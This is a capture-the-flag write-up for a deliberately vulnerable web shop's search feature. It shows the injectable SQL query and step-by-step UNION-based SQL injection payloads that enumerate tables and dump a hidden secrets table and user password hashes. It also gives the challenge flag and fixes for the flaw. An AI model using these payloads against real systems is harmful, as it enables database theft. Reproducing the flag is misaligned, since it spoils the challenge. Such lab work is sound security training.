# Challenge 2 - Leaky Search (Injection, medium)

**Goal:** read data the product search should never show.
**Flag:** `CMCTF{un10n_s3l3ct_4ll_th3_th1ngs}` (row `search_flag` of the hidden table `secrets`).

## Vulnerability

`models/Product.js`, `search()` puts the search term straight into the SQL text:

```js
`SELECT * FROM products WHERE hidden = 0 AND (name LIKE '%${term}%' OR description LIKE '%${term}%') ORDER BY id`
```

`controllers/productController.js` also prints the raw SQLite error message on the page, which
makes it easy to adjust the payload.

## Exploitation

1. Search for `mug'`: the page shows `Search failed: near "'%'": syntax error`. The input is
   inside the query. (A lone `'` happens to still be valid SQL and just returns nothing.)
2. Close the string and the parenthesis, then comment out the rest: `zzz%') --` gives an
   empty result instead of an error.
3. Find the number of columns. `SELECT *` from `products` returns 8 columns
   (`id, name, description, price, category, image, stock, hidden`). With fewer columns
   SQLite answers `SELECTs to the left and right of UNION do not have the same number of result columns`.
   ```
   zzz%') UNION SELECT 1,2,3,4,5,6,7,8 --
   ```
   A product card appears with name `2`: column 2 is printed as the product name.
4. List the tables (SQLite keeps them in `sqlite_master`):
   ```
   zzz%') UNION SELECT 0,name,sql,0,'t','/images/products/notes.svg',0,0 FROM sqlite_master WHERE type='table' --
   ```
   A table named `secrets` (`id, name, value`) shows up next to the shop tables.
5. Dump it:
   ```
   zzz%') UNION SELECT id,name || ' = ' || value,'',0,'s','/images/products/notes.svg',0,0 FROM secrets --
   ```
   One card reads `search_flag = CMCTF{...}`.

The same technique also dumps `users` (usernames, emails and unsalted SHA-256 password hashes).

Solve script: `node solutions/02-leaky-search.js [base_url]`

## Fix

- Bind the term as a parameter: `... name LIKE ? OR description LIKE ? ...` with
  `.all(`%${term}%`, `%${term}%`)` (the original code).
- Do not show database errors to users: log them and display a generic message.
- Give the web application a database account that cannot read internal tables (in SQLite,
  keep such data in another database file).
